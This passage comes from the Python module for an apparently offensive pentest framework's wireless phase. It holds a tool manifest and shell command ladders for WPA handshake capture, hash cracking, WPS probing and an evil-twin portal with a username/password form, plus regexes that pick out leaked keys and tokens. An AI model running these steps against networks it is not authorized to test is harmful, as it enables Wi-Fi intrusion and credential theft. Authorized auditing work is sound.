          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Finding Count Tally",
          "label": "Finding Count Tally",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_audit_reporting_finding_count_tally_wc.txt",
          "inputs": [
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            }
          ],
          "runner": "script",
          "binary": "wc",
          "args": [
            "-l",
            "{artifacts}/findings.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Exec Summary Verify",
          "label": "Exec Summary Verify",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_audit_reporting_exec_summary_verify_file.txt",
          "inputs": [
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            }
          ],
          "runner": "script",
          "binary": "file",
          "args": [
            "{artifacts}/wireless_exec.md"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Exec Summary Hash",
          "label": "Exec Summary Hash",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_audit_reporting_exec_summary_hash_sha256sum.txt",
          "inputs": [
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            }
          ],
          "runner": "script",
          "binary": "sha256sum",
          "args": [
            "{artifacts}/wireless_exec.md"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Final Json Export",
          "label": "Final Json Export",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_audit_reporting_final_json_export_python3.txt",
          "inputs": [
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "final_export.py",
            "--out",
            "{artifacts}/wireless_final.json"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        }
      ]
    }
  ],
  "providers": [
    {
      "name": "rfkill",
      "binary": "rfkill"
    },
    {
      "name": "ip",
      "binary": "ip"
    },
    {
      "name": "airmon-ng",
      "binary": "airmon-ng"
    },
    {
      "name": "iw",
      "binary": "iw"
    },
    {
      "name": "macchanger",
      "binary": "macchanger"
    },
    {
      "name": "ss",
      "binary": "ss"
    },
    {
      "name": "file",
      "binary": "file"
    },
    {
      "name": "sha256sum",
      "binary": "sha256sum"
    },
    {
      "name": "python3",
      "binary": "python3"
    },
    {
      "name": "airodump-ng",
      "binary": "airodump-ng"
    },
    {
      "name": "tcpdump",
      "binary": "tcpdump"
    },
    {
      "name": "tshark",
      "binary": "tshark"
    },
    {
      "name": "grep",
      "binary": "grep"
    },
    {
      "name": "sort",
      "binary": "sort"
    },
    {
      "name": "wc",
      "binary": "wc"
    },
    {
      "name": "kismet",
      "binary": "kismet"
    },
    {
      "name": "aircrack-ng",
      "binary": "aircrack-ng"
    },
    {
      "name": "cat",
      "binary": "cat"
    },
    {
      "name": "wash",
      "binary": "wash"
    },
    {
      "name": "nmcli",
      "binary": "nmcli"
    },
    {
      "name": "mdk4",
      "binary": "mdk4"
    },
    {
      "name": "aireplay-ng",
      "binary": "aireplay-ng"
    },
    {
      "name": "hcxdumptool",
      "binary": "hcxdumptool"
    },
    {
      "name": "hcxpcapngtool",
      "binary": "hcxpcapngtool"
    },
    {
      "name": "hashcat",
      "binary": "hashcat"
    },
    {
      "name": "ping",
      "binary": "ping"
    },
    {
      "name": "hostapd",
      "binary": "hostapd"
    },
    {
      "name": "dnsmasq",
      "binary": "dnsmasq"
    },
    {
      "name": "iptables",
      "binary": "iptables"
    },
    {
      "name": "curl",
      "binary": "curl"
    },
    {
      "name": "crunch",
      "binary": "crunch"
    },
    {
      "name": "john",
      "binary": "john"
    },
    {
      "name": "packetforge-ng",
      "binary": "packetforge-ng"
    },
    {
      "name": "reaver",
      "binary": "reaver"
    },
    {
      "name": "bully",
      "binary": "bully"
    },
    {
      "name": "onesixtyone",
      "binary": "onesixtyone"
    },
    {
      "name": "wpa_supplicant",
      "binary": "wpa_supplicant"
    },
    {
      "name": "bluetoothctl",
      "binary": "bluetoothctl"
    },
    {
      "name": "btgatt-client",
      "binary": "btgatt-client"
    },
    {
      "name": "btmon",
      "binary": "btmon"
    },
    {
      "name": "dig",
      "binary": "dig"
    },
    {
      "name": "arp-scan",
      "binary": "arp-scan"
    },
    {
      "name": "bettercap",
      "binary": "bettercap"
    },
    {
      "name": "kalibrate-rtl",
      "binary": "kalibrate-rtl"
    },
    {
      "name": "arping",
      "binary": "arping"
    },
    {
      "name": "fping",
      "binary": "fping"
    },
    {
      "name": "nmap",
      "binary": "nmap"
    },
    {
      "name": "nxc",
      "binary": "nxc"
    },
    {
      "name": "nc",
      "binary": "nc"
    },
    {
      "name": "hping3",
      "binary": "hping3"
    },
    {
      "name": "ls",
      "binary": "ls"
    },
    {
      "name": "diff",
      "binary": "diff"
    }
  ]
}
''')


# ---- v4.0.0 phase advancement runtime ----
V4_SCHEMA_VERSION = 4
V4_RESULT_SCHEMA = "84n.phase.result.v1"
V4_PHASE_ID = "wireless"
V4_ACCEPTS = ['interfaces', 'wireless_targets', 'captures', 'credentials', 'handshakes']
V4_ADVANCED = {'wireless.interface-setup': [('Signal Aware Adapter Setup', 'output/wireless/adapter_setup.txt', ['iw dev 2>/dev/null | head -40 || true; iwconfig 2>/dev/null | head -40 || true; rfkill list 2>/dev/null | head -30 || true', "command -v airmon-ng >/dev/null 2>&1 && airmon-ng 2>/dev/null | head -20 || echo 'airmon-missing'; command -v hcxdumptool >/dev/null 2>&1 && hcxdumptool --version 2>/dev/null | head -1 || true"])], 'wireless.ap-discovery': [('Signal Aware Survey Orchestrator', 'output/wireless/survey.txt', ["for i in wlan0 wlan1 wlan2; do iw dev $i scan 2>/dev/null | grep -E '^BSS|SSID:|signal:|freq:|capability:' | head -80 && break; done || true", 'command -v airodump-ng >/dev/null 2>&1 && airodump-ng --output-format csv -w {outdir}/artifacts/survey wlan0 2>/dev/null | head -5 || true; ls -la {outdir}/artifacts/ 2>/dev/null | head -20'])], 'wireless.handshake-capture': [('Capture Quality Ladder', 'output/wireless/capture_quality.txt', ["printf 'bssid=%s channel=%s iface=%s\\n' '{bssid}' '{channel}' '{iface}'; iw dev 2>/dev/null | grep -E 'Interface|channel' | head -20 || true", "command -v hcxdumptool >/dev/null 2>&1 && hcxdumptool -i '{iface}' --enable_status=1 --tot=10 -o {outdir}/artifacts/capture.pcapng 2>/dev/null | head -10 || echo 'hcxdumptool-missing'", 'command -v hcxpcapngtool >/dev/null 2>&1 && hcxpcapngtool -o {outdir}/artifacts/hash.hc22000 {outdir}/artifacts/capture.pcapng 2>/dev/null | head -20 || true; ls -la {outdir}/artifacts/*.hc22000 2>/dev/null || true'])], 'wireless.wpa-crack': [('WPA Words Rules Ladder', 'output/wireless/wpa_crack.txt', ['for f in {outdir}/artifacts/*.hc22000 {outdir}/artifacts/*.cap; do [ -f "$f" ] && echo "capture $f"; done', 'command -v hashcat >/dev/null 2>&1 && hashcat -m 22000 --show {outdir}/artifacts/hash.hc22000 2>/dev/null | head -20 || true', "command -v aircrack-ng >/dev/null 2>&1 && echo 'aircrack-ng available' || true"])], 'wireless.wps-attacks': [('WPS Lockout Aware Ladder', 'output/wireless/wps_ladder.txt', ["command -v wash >/dev/null 2>&1 && wash -i '{iface}' 2>/dev/null | head -30 || echo 'wash-missing'", "command -v reaver >/dev/null 2>&1 && reaver --help 2>/dev/null | head -3 || echo 'reaver-missing'; printf 'bssid=%s lockout-aware=1\\n' '{bssid}'"])], 'wireless.evil-twin': [('Evil Twin Portal Ladder', 'output/wireless/evil_twin.txt', ["printf 'iface=%s ssid=%s\\n' '{iface}' '{ssid}'; command -v hostapd >/dev/null 2>&1 && hostapd -v 2>&1 | head -1 || echo 'hostapd-missing'", "command -v dnsmasq >/dev/null 2>&1 && dnsmasq --version 2>/dev/null | head -1 || echo 'dnsmasq-missing'; mkdir -p {outdir}/artifacts/portal; printf '<form><input name=user><input name=pass></form>\\n' > {outdir}/artifacts/portal/index.html; cat {outdir}/artifacts/portal/index.html"])], 'wireless.bt-recon': [('BLE Device Inventory', 'output/wireless/ble_inventory.txt', ["command -v bluetoothctl >/dev/null 2>&1 && (bluetoothctl --version; timeout 5 bluetoothctl scan on 2>/dev/null | head -30) || echo 'bluetoothctl-missing'", 'command -v hcitool >/dev/null 2>&1 && hcitool dev 2>/dev/null | head -10 || true'])], 'wireless.packet-analysis': [('Packet Capture Analysis Ladder', 'output/wireless/packet_analysis.txt', ['for f in {outdir}/artifacts/*.pcap {outdir}/artifacts/*.pcapng; do [ -f "$f" ] && echo "pcap $f"; done', "command -v tshark >/dev/null 2>&1 && tshark -r '{capture}' -q -z io,phs 2>/dev/null | head -40 || true; command -v strings >/dev/null 2>&1 && strings '{capture}' 2>/dev/null | head -20 || true"])]}

def _v4_slug(s):
    return re.sub(r"[^a-z0-9]+", "_", str(s).lower()).strip("_") or "x"

def _v4_load_bindings(inputs, run_dir):
    inputs = inputs or {}
    spec = inputs.get("input_bindings") or inputs.get("input-bindings") or os.environ.get("E84N_INPUT_BINDINGS", "")
    data = {}
    if spec:
        try:
            if isinstance(spec, str) and os.path.isfile(spec):
                data = json.loads(open(spec, encoding="utf-8").read())
            elif isinstance(spec, str) and spec.strip().startswith("{"):
                data = json.loads(spec)
        except Exception:
            data = {}
    if not data:
        one = inputs.get("input_output") or inputs.get("input-output")
        if one:
            data = {"input_output": one}
    bound = []
    tokens = {}
    bind_dir = os.path.join(run_dir, "bindings")
    if data:
        os.makedirs(bind_dir, exist_ok=True)
    for key, val in (data or {}).items():
        path = ""
        meta = {"input_key": str(key)}
        try:
            if isinstance(val, dict):
                for mk in ("output_id", "source_action", "source_timestamp", "source_capability", "source_phase"):
                    if val.get(mk) is not None:
                        meta[mk] = val.get(mk)
                cand = val.get("path") or val.get("artifact_path") or val.get("file") or val.get("out_file")
                if cand and os.path.isfile(str(cand)):
                    path = str(cand)
                elif cand and os.path.isfile(os.path.join(run_dir, str(cand))):
                    path = os.path.join(run_dir, str(cand))
                elif isinstance(val.get("lines"), list):
                    path = os.path.join(bind_dir, _v4_slug(key) + ".txt")
                    open(path, "w", encoding="utf-8").write("\n".join(str(x) for x in val["lines"]) + "\n")
                elif val.get("json") is not None:
                    path = os.path.join(bind_dir, _v4_slug(key) + ".json")
                    open(path, "w", encoding="utf-8").write(json.dumps(val["json"], indent=2))
            elif isinstance(val, list):
                path = os.path.join(bind_dir, _v4_slug(key) + ".txt")
                open(path, "w", encoding="utf-8").write("\n".join(str(x) for x in val) + "\n")
            elif isinstance(val, str):
                if os.path.isfile(val):
                    path = val
                elif os.path.isfile(os.path.join(run_dir, val)):
                    path = os.path.join(run_dir, val)
                else:
                    path = os.path.join(bind_dir, _v4_slug(key) + ".txt")
                    open(path, "w", encoding="utf-8").write(val + "\n")
        except Exception:
            path = ""
        if path:
            meta["path"] = path
            bound.append(meta)
            sk = re.sub(r"[^A-Za-z0-9]+", "_", str(key)).strip("_")
            base = re.sub(r"_from$", "", sk)
            for tok in (key, "bound_" + sk, "bound_" + sk + "_file", "bound_" + base, "bound_" + base + "_file", base + "_file", key + "_file"):
                tokens[tok] = path
    return bound, tokens

def _v4_apply_bindings(ctx, inputs, run_dir):
    bound, tokens = _v4_load_bindings(inputs, run_dir)
    if hasattr(ctx, "tokens"):
        ctx.tokens.update(tokens)
    if hasattr(ctx, "vars"):
        ctx.vars.update(tokens)
    ctx._v4_bound = bound
    return bound

def _v4_parse_evidence(phase, kind, text):
    lines = [l for l in str(text).splitlines() if l.strip()]
    assets = []
    seen = set()
    def add(k, v, attrs=None):
        v = str(v).strip().strip('",\'')
        if not v or (k, v) in seen:
            return
        seen.add((k, v))
        assets.append({"kind": k, "key": v, "attrs": attrs or {}})
    for line in lines:
        s = line.strip()
        for m in re.findall(r"https?://[^\s'\"<>]+", s):
            add("url", m)
        for m in re.findall(r"\b(?:\d{1,3}\.){3}\d{1,3}\b", s):
            add("ip", m)
        for m in re.findall(r"[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}", s):
            add("email", m)
        for m in re.findall(r"\bCVE-\d{4}-\d{3,7}\b", s):
            add("cve", m)
        for m in re.findall(r"\b(?:[a-zA-Z0-9-]+\.)+[a-zA-Z]{2,}\b", s):
            add("host", m)
        for m in re.findall(r"(?i)(?:uid=\d+\([^)]*\)|root|administrator|SYSTEM|www-data)", s):
            add("proof", m)
        for m in re.findall(r"(AKIA[0-9A-Z]{16}|ASIA[0-9A-Z]{16}|AIza[0-9A-Za-z_\-]{35}|gh[pousr]_[A-Za-z0-9]{20,}|sk_live_[A-Za-z0-9]{16,}|eyJ[A-Za-z0-9_\-]{10,}\.[A-Za-z0-9_\-]{10,})", s):
            add("secret", m)
        for m in re.findall(r"\b(HTB|flag|CTF|picoCTF)\{[^}]{1,200}\}", s):
            add("flag", m)
        if phase in ("exploitation", "escalation", "credentials", "lateral", "persistence"):
            for m in re.findall(r"(?i)\b(valid|success|vulnerable|exploitable|SUCCESS|root|session|open|reachable)\b", s):
                add("indicator", m.lower())
        elif len(s) > 3 and phase in ("payload", "wireless"):
            add("line", s[:220])
    findings = []
    for line in lines:
        s = line.strip()
        if re.search(r"(?i)(vulnerab|exploit|rce|root|admin|valid|success|secret|token|password|flag|inject|ssrf|xss|ssti|shell|session|handshake|wpa|wps)", s):
            findings.append({"title": s[:120], "detail": s[:500], "severity": "info", "confidence": 0.5, "evidence_ref": kind})
    return {"schema_version": "v1", "assets": assets, "findings": findings[:200], "unparsed_count": max(0, len(lines) - len(assets))}

def _v4_kind_for(cap_id):
    return str(cap_id).split(".")[-1].replace("-", "_")

def _v4_bindings_for(cap_id, extra=None):
    b = [{"key": "outputs_from", "type": "output", "mode": "file", "required": False,
          "accepts": {"kinds": V4_ACCEPTS, "phases": ['wireless', 'credentials', 'recon']}}]
    if extra:
        b = list(extra) + b
    return b

def _v4_upgrade_chain(op, parser_id):
    if op.get("chain"):
        return op["chain"]
    steps = []
    raw_steps = op.get("steps")
    if isinstance(raw_steps, list) and raw_steps:
        for idx, item in enumerate(raw_steps):
            name = "step%d" % idx
            tool = "shell"
            if isinstance(item, dict):
                name = str(item.get("name", name)); tool = str(item.get("name", op.get("binary", "shell")))
            elif isinstance(item, (list, tuple)) and len(item) >= 2:
                name = str(item[0]); tool = str(item[0])
            steps.append((name, tool))
    if not steps:
        providers = op.get("providers") or []
        if providers:
            steps = [(str(p), str(p)) for p in providers]
        else:
            steps = [(str(op.get("binary") or "shell"), str(op.get("binary") or "shell"))]
    return [{"name": str(n), "tool": t, "role": "resolve" if i == 0 else "probe", "required": False,
             "continue_on_fail": True, "in": ["{prev}"] if i > 0 else [], "out": "chain/%02d_%s/stdout.txt" % (i, _v4_slug(n)), "parser": parser_id}
            for i, (n, t) in enumerate(steps)]

def _v4_upgrade_manifest(m, phase, phase_dict=None, timeout_class_default="normal"):
    if not isinstance(m, dict):
        return m
    m["schema"] = V4_SCHEMA_VERSION
    m.setdefault("engine_min_version", "2.0.0")
    phase_info = m.get("phase") or phase_dict or {"id": phase, "name": phase.title(), "order": 0}
    if isinstance(phase_info, str):
        phase_info = {"id": phase, "name": phase.title(), "order": 0}
    m["phase"] = phase_info
    parsers = set()
    for cap in m.get("capabilities", []):
        cap["schema"] = V4_SCHEMA_VERSION
        kind = _v4_kind_for(cap.get("id", ""))
        parser_id = phase + "_" + kind + "_json"
        cap["parser"] = parser_id
        cap["phase"] = phase
        for op in cap.get("operations", []):
            op["parser"] = parser_id
            op["phase"] = phase
            op["risk"] = op.get("risk") or cap.get("risk", "R1")
            op["evidence_kind"] = op.get("evidence_kind") or kind
            op["output_contract"] = op.get("output_contract") or {
                "schema": "84n.output.v1", "kind": kind,
                "fields": ["key", "attrs", "evidence_ref"],
                "artifact_roles": ["raw", "normalized", "summary"]}
            op["input_bindings"] = op.get("input_bindings") or _v4_bindings_for(cap.get("id", ""))
            op["chain"] = _v4_upgrade_chain(op, parser_id)
            op["wordlist_refs"] = op.get("wordlist_refs") or []
            op.setdefault("timeout_class", timeout_class_default)
            parsers.add(parser_id)
    m["parsers"] = sorted(parsers)
    return m

def _v4_emit(ctx, capdef, opdef, out, raw, target, steps=None):
    try:
        text = open(out, "r", encoding="utf-8", errors="ignore").read() if os.path.isfile(out) else ""
    except Exception:
        text = ""
    kind = _v4_kind_for(capdef.get("id", ""))
    parser_id = (opdef.get("parser") if opdef.get("parser") not in (None, "", "lines", "json") else V4_PHASE_ID + "_" + kind + "_json")
    parsed = _v4_parse_evidence(V4_PHASE_ID, kind, text)
    digest = hashlib.sha256(text.encode("utf-8", errors="ignore")).hexdigest()
    finished = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
    artifacts = [{"kind": kind, "path": os.path.relpath(out, ctx.run_dir) if out else "", "lines": len([l for l in text.splitlines() if l.strip()]), "size": os.path.getsize(out) if out and os.path.isfile(out) else 0, "sha256": digest, "parser": parser_id}]
    if raw and os.path.isfile(raw):
        artifacts.append({"kind": "raw", "path": os.path.relpath(raw, ctx.run_dir), "size": os.path.getsize(raw)})
    outputs = [{"kind": kind, "schema": "84n.output.v1", "parser_id": parser_id,
                "path": artifacts[0]["path"], "preview": text[:4000], "tags": [V4_PHASE_ID, kind],
                "parsed": parsed, "artifacts": artifacts}]
    st = steps if steps is not None else _v4_upgrade_chain(opdef, parser_id)
    status = "done" if text.strip() and not text.startswith("empty_reason:") else "partial"
    envelope = {
        "schema": V4_RESULT_SCHEMA, "phase": V4_PHASE_ID,
        "capability_id": capdef.get("id", ""), "action": opdef.get("name", ""),
        "target": target or "", "status": status,
        "exit_code": 0 if status == "done" else 1,
        "started_at": finished, "finished_at": finished, "duration_ms": 0,
        "steps": st, "artifacts": artifacts, "outputs": outputs,
        "parsed": parsed, "input_outputs": getattr(ctx, "_v4_bound", []),
        "errors": [], "output_contract": opdef.get("output_contract", {}),
    }
    try:
        rp = os.environ.get("E84N_RESULT_PATH", "").strip() or os.path.join(ctx.run_dir, "result.json")
        os.makedirs(os.path.dirname(rp), exist_ok=True)
        open(rp, "w", encoding="utf-8").write(json.dumps(envelope, indent=2))
        open(os.path.join(ctx.run_dir, "outputs.json"), "w", encoding="utf-8").write(json.dumps({
            "schema": "84n.outputs.v1", "phase": V4_PHASE_ID,
            "capability_id": capdef.get("id", ""), "action": opdef.get("name", ""),
            "target": target or "", "created_at": finished,
            "outputs": outputs, "input_outputs": getattr(ctx, "_v4_bound", []),
        }, indent=2))
    except Exception:
        pass
    return envelope

def _v4_selftest():
    m = manifest() if "manifest" in globals() and callable(globals().get("manifest")) else build_manifest() if "build_manifest" in globals() else MANIFEST
    caps = m.get("capabilities", [])
    ops = [o for c in caps for o in c.get("operations", [])]
    errors = []
    if m.get("schema") != 4: errors.append("schema != 4")
    if any(not o.get("chain") for o in ops): errors.append("missing chain")
    if any(not o.get("input_bindings") for o in ops): errors.append("missing input_bindings")
    if any(not o.get("parser") for o in ops): errors.append("missing parser")
    names = {o.get("name") for o in ops}
    for adv in V4_ADVANCED.values():
        for item in adv:
            if item[0].upper() not in names and item[0] not in names:
                errors.append("advanced missing: " + item[0])
    parsed = _v4_parse_evidence(V4_PHASE_ID, "x", "https://x.test 1.2.3.4 CVE-2024-1234 root")
    if not any(a["kind"] == "cve" for a in parsed["assets"]): errors.append("parser fixture")
    print(json.dumps({"ok": not errors, "phase": V4_PHASE_ID, "schema": m.get("schema"), "capabilities": len(caps), "operations": len(ops), "errors": errors}, indent=2))
    return 0 if not errors else 1


def _v4_adv_json_op(name, out, cmds):
    return {"name": name, "label": name, "binary": "bash", "args": ["-lc", "true"], "runner": "script",
            "out_file": out, "output": "lines", "parser": V4_PHASE_ID + "_json", "timeout": 600,
            "inputs": [{"key": "target", "type": "text", "required": False, "default": "", "help": "target"}],
            "steps": [{"name": "bash", "cmd": c} for c in cmds],
            "network": False, "risk": "R1", "noise": "low", "idempotent": True, "phase": V4_PHASE_ID}

def _v4_add_json_advanced(m):
    caps = {c.get("id"): c for c in m.get("capabilities", [])}
    for cid, items in V4_ADVANCED.items():
        c = caps.get(cid)
        if not c:
            continue
        existing = {o.get("name") for o in c.get("operations", [])}
        for name, out, cmds in items:
            if name not in existing:
                c.setdefault("operations", []).append(_v4_adv_json_op(name, out, cmds))
    return m

def _v4_init_manifest(m):
    return _v4_upgrade_manifest(_v4_add_json_advanced(m), V4_PHASE_ID, PHASE if isinstance(PHASE, dict) else None)

MANIFEST = _v4_init_manifest(MANIFEST)

def norm(s):
    return re.sub(r"[^a-z0-9]+", "", str(s).lower())
def slug(s):
    return re.sub(r"[^a-zA-Z0-9._-]+", "_", str(s)).strip("_") or "run"
def payload_dir():
    v = os.environ.get("E84N_PAYLOAD_DIR", "").strip()
    if v: return os.path.abspath(v)
    d = os.environ.get("E84N_DATA_DIR", "").strip() or "./data"
    return os.path.abspath(os.path.join(d, "payloads"))
def split_target(target):
    t = (target or "").strip(); u=t
    if "://" not in u: u = "http://" + u
    p = urllib.parse.urlsplit(u)
    host = p.hostname or t.replace("https://", "").replace("http://", "").split("/")[0].split(":")[0]
    scheme = p.scheme or "http"; port = p.port or (443 if scheme == "https" else 80)
    return {"target":t,"url":t if "://" in t else "%s://%s" % (scheme, host),"host":host,"domain":host,"scheme":scheme,"port":str(port),"root":"%s://%s" % (scheme, host),"base":"%s://%s:%s" % (scheme, host, port)}
class Ctx:
    def __init__(self, target, inputs, run_dir):
        self.inputs=dict(inputs or {}); self.run_dir=run_dir; self.vars=split_target(target)
        self.vars.update({k:str(v) for k,v in self.inputs.items() if v is not None})
        self.vars.setdefault("outdir", run_dir); self.vars.setdefault("run_dir", run_dir); self.vars.setdefault("payload_dir", payload_dir())
        os.makedirs(run_dir, exist_ok=True)
    def get(self, key, default=""):
        if key in self.vars and self.vars[key] not in (None, ""): return str(self.vars[key])
        if key in self.inputs and self.inputs[key] not in (None, ""): return str(self.inputs[key])
        env=os.environ.get("E84N_" + key.upper())
        if env: return env
        return default
    def resolve(self, s):
        if s is None: return ""
        out=str(s)
        def repl(m):
            k=m.group(1); return self.get(k, "{" + k + "}")
        return re.sub(r"\{([^{}]+)\}", repl, out)
def ensure_parent(path):
    d=os.path.dirname(path)
    if d: os.makedirs(d, exist_ok=True)
def run_cmd(cmd, timeout, run_dir):
    p=subprocess.run(cmd, shell=True, cwd=run_dir, text=True, capture_output=True, timeout=timeout)
    return p.returncode, p.stdout or "", p.stderr or ""
def run_op(ctx, capdef, opdef):
    out=os.path.join(ctx.run_dir, opdef.get("out_file") or (slug(capdef["id"]+"_"+opdef["name"]) + ".txt"))
    tmp=out+".tmp"; raw=out+".raw"; ensure_parent(out); ensure_parent(tmp)
    for p in (tmp, raw):
        if os.path.exists(p): os.remove(p)
    failures=[]; steps=opdef.get("steps", [])
    if not steps:
        cmd=" ".join([opdef.get("binary","python3")] + [str(a) for a in opdef.get("args",[])])
        steps=[{"name":opdef.get("binary","python3"),"cmd":cmd}]
    for i, step in enumerate(steps, 1):
        if isinstance(step, dict): binary=step.get("name") or opdef.get("binary","python3"); cmd=step.get("cmd") or ""
        elif isinstance(step, (list, tuple)) and len(step)>=2: binary=str(step[0]); cmd=str(step[1])
        else: binary=opdef.get("binary","python3"); cmd=str(step)
        rendered=ctx.resolve(cmd).replace("{out}",out).replace("{tmp}",tmp).replace("{raw}",raw).replace("{outdir}",ctx.run_dir)
        with open(raw,"a",encoding="utf-8") as rf:
            rf.write("### PROVIDER: %s\n" % binary); rf.write("### CMD: %s\n" % rendered)
        if shutil.which(binary) is None and binary not in ("bash","sh","python3","printf"):
            with open(raw,"a",encoding="utf-8") as rf: rf.write("### END PROVIDER: %s (exit=127 missing)\n\n" % binary)
            failures.append("%s:missing" % binary); continue
        timeout=int(opdef.get("timeout",900) or 900); t0=time.time()
        try: rc, stdout, stderr = run_cmd(rendered, timeout, ctx.run_dir)
        except subprocess.TimeoutExpired as exc: rc=124; stdout=exc.stdout or ""; stderr=(exc.stderr or "") + "\nTIMEOUT"
        except Exception as exc: rc=1; stdout=""; stderr="ERROR %s" % exc
        elapsed=round(time.time()-t0,3)
        with open(raw,"a",encoding="utf-8") as rf:
            if stdout: rf.write(stdout if stdout.endswith("\n") else stdout+"\n")
            if stderr: rf.write(stderr if stderr.endswith("\n") else stderr+"\n")
            rf.write("### END PROVIDER: %s (exit=%s elapsed=%ss)\n\n" % (binary, rc, elapsed))
        if rc not in (0,): failures.append("%s:exit%s" % (binary, rc))
    final = tmp if os.path.exists(tmp) and os.path.getsize(tmp)>0 else raw
    if os.path.exists(final): shutil.copyfile(final, out)
    else:
        with open(out,"w",encoding="utf-8") as f: f.write("empty_reason: no output\n")
    if os.path.exists(tmp): os.remove(tmp)
    lines=[]
    with open(out,"r",encoding="utf-8",errors="ignore") as f:
        for line in f:
            line=line.rstrip("\n")
            if line: lines.append(line)
    digest=hashlib.sha256(("\n".join(lines)).encode("utf-8",errors="ignore")).hexdigest()
    meta={"capability":capdef["id"],"action":opdef["name"],"target":ctx.get("target") or ctx.get("url"),"out_file":out,"raw_file":raw,"sha256":digest,"findings":len(lines),"failures":failures,"ts":time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())}
    with open(out+".meta.json","w",encoding="utf-8") as f: json.dump(meta,f,indent=2)
    print("\n".join(lines[:200]) if lines else "empty_reason: no findings for %s:%s" % (capdef["id"], opdef["name"]))
    print("\n[out_file] %s" % out); print("[sha256] %s" % digest); print("[findings] %s" % len(lines))
    if failures: print("[provider_failures] %s" % ",".join(failures))
    return 0 if (lines or not failures) else 2
def _normalize_manifest(m):
    for c in m.get('capabilities', []):
        c['label'] = ' '.join(str(c.get('label','')).upper().split())
        for o in c.get('operations', []):
            o['name'] = ' '.join(str(o.get('name','')).upper().split())
            if 'label' in o:
                o['label'] = ' '.join(str(o.get('label','')).upper().split())
    return m

def manifest(): return MANIFEST
def parse_argv(argv):
    out={}; i=0
    while i < len(argv):
        a=argv[i]
        if a.startswith("--"):
            k=a[2:]
            if "=" in k: k,v=k.split("=",1); out[k]=v; i+=1; continue
            if i+1 < len(argv) and not argv[i+1].startswith("--"): out[k]=argv[i+1]; i+=2
            else: out[k]="true"; i+=1
            continue
        i+=1
    return out
def find_cap(cid):
    caps=MANIFEST.get("capabilities",[])
    for c in caps:
        if c["id"]==cid or norm(c["id"])==norm(cid): return c
    for c in caps:
        if norm(cid) in norm(c["id"]): return c
    raise SystemExit("unknown capability: %s" % cid)
def find_op(capdef,name):
    for o in capdef.get("operations",[]):
        if o["name"]==name or norm(o["name"])==norm(name): return o
    for o in capdef.get("operations",[]):
        if norm(name) in norm(o["name"]) or norm(o["name"]) in norm(name): return o
    raise SystemExit("unknown action: %s for %s" % (name, capdef["id"]))

_orig_run_op = run_op
def run_op(ctx, capdef, opdef):
    _v4_apply_bindings(ctx, ctx.inputs, ctx.run_dir)
    rc = _orig_run_op(ctx, capdef, opdef)
    out_file = opdef.get("out_file") or (slug(capdef.get("id", "") + "_" + opdef.get("name", "")) + ".txt")
    out = os.path.join(ctx.run_dir, out_file)
    raw = out + ".raw"
    target = ctx.get("target") or ctx.get("url") if hasattr(ctx, "get") else ""
    _v4_emit(ctx, capdef, opdef, out, raw, target)
    return rc


def main():
    args=parse_argv(sys.argv[1:])
    if args.get("selftest") == "true" or args.get("selftest") is True:
        return _v4_selftest()
    if "manifest" in args: print(json.dumps(_normalize_manifest(manifest()), indent=2)); return 0
    if "run" not in args: print("usage: wireless.py --manifest | --run --capability <id> --action <name> --target <value>"); return 1
    cap_id=args.get("capability"); action=args.get("action"); target=args.get("target","")
    if not cap_id or not action: raise SystemExit("--run requires --capability and --action")
    capdef=find_cap(cap_id); opdef=find_op(capdef, action)
    inputs={}
    for k,v in args.items():
        if k in ("run","capability","action","manifest"): continue
        inputs[k]=v
    if not target and "url" in inputs: target=inputs["url"]
    if not target and "host" in inputs: target=inputs["host"]
    run_dir=args.get("outdir") or os.environ.get("E84N_RUN_DIR") or os.path.join(os.getcwd(), "runs", "wireless-%s" % slug(capdef["id"]))
    run_dir=os.path.abspath(run_dir); ctx=Ctx(target, inputs, run_dir)
    meta={"phase":PHASE["id"],"version":VERSION,"capability":capdef["id"],"action":opdef["name"],"target":target,"inputs":inputs,"started":time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())}
    with open(os.path.join(run_dir,"run.json"),"w",encoding="utf-8") as f: json.dump(meta,f,indent=2)
    code=run_op(ctx,capdef,opdef)
    meta["finished"]=time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
    with open(os.path.join(run_dir,"run.json"),"w",encoding="utf-8") as f: json.dump(meta,f,indent=2)
    return code
if __name__ == "__main__": sys.exit(main())
